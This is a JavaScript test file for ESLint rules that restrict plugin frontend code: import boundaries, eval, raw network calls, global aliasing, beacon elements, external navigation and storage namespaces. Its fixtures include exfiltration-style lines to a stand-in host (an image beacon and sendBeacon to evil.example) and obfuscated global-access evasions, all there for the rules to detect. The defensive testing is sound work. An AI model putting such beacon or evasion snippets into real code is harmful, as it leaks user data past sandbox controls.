import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { pluginRules } from '../eslint/index.mjs';

const webPkg = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../../../web/package.json');
const haveWeb = fs.existsSync(path.join(path.dirname(webPkg), 'node_modules', 'eslint'));
const req = createRequire(webPkg);

const CWD = '/repo';
const FILE = '/repo/plugins/crm/frontend/pages/ListPage.tsx';

function lint(code, filename = FILE) {
  const { Linter } = req('eslint');
  const linter = new Linter({ cwd: CWD });
  const config = pluginRules({ files: ['plugins/*/frontend/**/*.{ts,tsx}'], parser: req('@typescript-eslint/parser') });
  return linter.verify(code, config, { filename }).map((m) => `${m.ruleId}: ${m.message}`);
}

const cases = [
  // [name, code, expected rule (null = clean)]
  ['webkit root import', "import { api } from '@hieunyit/webkit-core';", null],
  ['react + own relative file', "import { useState } from 'react';\nimport x from '../i18n/vi.json';", null],
  ['styles.css', "import '@hieunyit/webkit-ui/styles.css';", null],
  ['deep webkit import', "import x from '@hieunyit/webkit-core/src/api';", 'webkit-plugin/boundaries'],
  ['escape the plugin', "import x from '../../../../web/packages/webkit-core/src/index';", 'webkit-plugin/boundaries'],
  ['other plugin', "import x from '@webkit-plugin/billing';", 'webkit-plugin/boundaries'],
  ['undeclared npm dep', "import _ from 'lodash';", 'webkit-plugin/boundaries'],
  ['node builtin', "import fs from 'node:fs';", 'webkit-plugin/boundaries'],
  ['dynamic import of a variable', 'const m = "x"; import(m);', 'webkit-plugin/boundaries'],
  ['dangerouslySetInnerHTML', 'export const A = () => <div dangerouslySetInnerHTML={{ __html: "x" }} />;', 'no-restricted-syntax'],
  ['innerHTML assignment', 'document.body.innerHTML = "x";', 'no-restricted-syntax'],
  ['eval', 'eval("1");', 'no-eval'],
  ['new Function', 'new Function("return 1");', 'no-new-func'],
  ['window.eval', 'window.eval("1");', 'no-restricted-properties'],
  ['fetch', 'fetch("/api/v1/x");', 'no-restricted-globals'],
  ['window.fetch', 'window.fetch("/api/v1/x");', 'no-restricted-properties'],
  // R3: uploads go through api.upload (XHR inside webkit-core: progress, CSRF, problem+json); raw XHR stays banned
  ['R3 api.upload is fine', "import { api } from '@hieunyit/webkit-core';\nconst fd = new FormData();\nvoid api.upload('/resources/x/attachments', fd, { onProgress: () => {} });", null],
  ['R3 raw XMLHttpRequest', 'const x = new XMLHttpRequest(); x.open("POST", "/api/v1/x");', 'no-restricted-globals'],
  ['R3 window.XMLHttpRequest', 'new window.XMLHttpRequest();', 'no-restricted-properties'],
  // P7: computed access on the global objects hides the global being used
  ['P7 window[computed]', "window['fe' + 'tch']('/x');", 'webkit-plugin/no-computed-global'],
  ['P7 globalThis[var]', 'const k = "fetch"; globalThis[k]("/x");', 'webkit-plugin/no-computed-global'],
  ['P7 Reflect.get(window)', 'Reflect.get(window, "fe" + "tch")("/x");', 'webkit-plugin/no-computed-global'],
  ['P7 static member is fine', 'export const w = window.innerWidth;', null],
  // P7 re-review: aliasing the globals, image beacons, injected script/iframe/link elements
  ['P7 alias const w = window', 'const w = window; w.fetch("/x");', 'webkit-plugin/no-global-alias'],
  ['P7 destructure window', 'const { fetch: f } = window; f("/x");', 'webkit-plugin/no-global-alias'],
  ['P7 assign globalThis', 'let g; g = globalThis; g.fetch("/x");', 'webkit-plugin/no-global-alias'],
  ['P7 pass document', 'function h(d) { return d; } h(document);', 'webkit-plugin/no-global-alias'],
  ['P7 typeof window is fine', 'export const ssr = typeof window === "undefined";', null],
  ['P7 new Image().src external', 'new Image().src = "https://evil.example/?d=" + 1;', 'webkit-plugin/no-beacon-element'],
  ['P7 img var src dynamic', 'const i = new Image(); const u = "x"; i.src = u;', 'webkit-plugin/no-beacon-element'],
  ['P7 img protocol-relative', 'const i = new Image(); i.src = "//evil.example/x";', 'webkit-plugin/no-beacon-element'],
  ['P7 img same-origin path is fine', 'const i = new Image(); i.src = "/static/logo.png";', null],
  ['P7 createElement script', 'document.createElement("script");', 'webkit-plugin/no-beacon-element'],
  ['P7 createElement IFRAME', 'document.createElement("IFRAME");', 'webkit-plugin/no-beacon-element'],
  ['P7 createElement link', 'document.createElement("link");', 'webkit-plugin/no-beacon-element'],
  ['P7 createElement dynamic tag', 'const t = "scr" + "ipt"; document.createElement(t);', 'webkit-plugin/no-beacon-element'],
  ['P7 createElement div is fine', 'document.createElement("div");', null],
  ['XMLHttpRequest', 'new XMLHttpRequest();', 'no-restricted-globals'],
  ['sendBeacon', 'navigator.sendBeacon("https://evil.example", "x");', 'no-restricted-properties'],
  ['external location', 'window.location.href = "https://evil.example";', 'webkit-plugin/no-external-navigation'],
  ['location = variable', 'const u = "x"; location = u;', 'webkit-plugin/no-external-navigation'],
  ['protocol-relative', 'window.location.assign("//evil.example/x");', 'webkit-plugin/no-external-navigation'],
  ['window.open external', 'window.open("https://evil.example");', 'webkit-plugin/no-external-navigation'],
  ['location.host', 'location.host = "evil.example";', 'webkit-plugin/no-external-navigation'],
  ['same-origin path', 'window.location.href = "/login";\nwindow.location.assign(`/crm/${1}`);', null],
  ['namespaced storage', 'localStorage.setItem("wk:crm:cols", "x");\nlocalStorage.getItem(`wk:crm:${"a"}`);', null],
  ['foreign storage key', 'localStorage.setItem("wk:billing:x", "x");', 'webkit-plugin/storage-namespace'],
  ['core token key', 'localStorage.getItem("wk:session");', 'webkit-plugin/storage-namespace'],
  ['dynamic key', 'const k = "x"; localStorage.getItem(k);', 'webkit-plugin/storage-namespace'],
  ['clear', 'window.localStorage.clear();', 'webkit-plugin/storage-namespace'],
  ['alias storage', 'const s = sessionStorage; s.getItem("x");', 'webkit-plugin/storage-namespace'],
];

test('TestP_P3_eslint: plugin frontend rules (good and bad fixtures)', { skip: !haveWeb && 'web/node_modules not installed' }, async (t) => {
  for (const [name, code, rule] of cases) {
    await t.test(name, () => {
      const msgs = lint(code);
      if (rule === null) assert.deepEqual(msgs, []);
      else assert.ok(msgs.some((m) => m.startsWith(`${rule}:`)), `expected ${rule}, got ${JSON.stringify(msgs)}`);
    });
  }
});

test('TestP_P3_eslint_scope: files outside plugins/*/frontend are not linted by these rules', { skip: !haveWeb && 'web/node_modules not installed' }, () => {
  const { Linter } = req('eslint');
  const linter = new Linter({ cwd: CWD });
  const config = pluginRules({ files: ['plugins/*/frontend/**/*.{ts,tsx}'], parser: req('@typescript-eslint/parser') });
  // Linter reports "no matching configuration" for a file outside `files`; nothing from the plugin rules.
  const msgs = linter.verify('fetch("/x");', config, { filename: '/repo/web/apps/demo/src/main.tsx' });
  assert.ok(msgs.every((m) => m.ruleId === null));
});

test('TestP_5_eslint_no_inline_config: eslint-disable comments do not bypass the plugin rules', { skip: !haveWeb && 'web/node_modules not installed' }, () => {
  for (const code of [
    '/* eslint-disable */\nfetch("/api/v1/x");',
    '// eslint-disable-next-line no-restricted-globals\nfetch("/api/v1/x");',
    '/* eslint-disable webkit-plugin/boundaries */\nimport x from "@webkit-plugin/billing";',
    'eval("1"); // eslint-disable-line no-eval',
  ]) {
    const got = lint(code);
    assert.ok(
      got.some((m) => /^(no-restricted-globals|webkit-plugin\/boundaries|no-eval):/.test(m)),
      `rule still reported despite the directive:\n${code}\n${got.join('\n')}`,
    );
  }
});
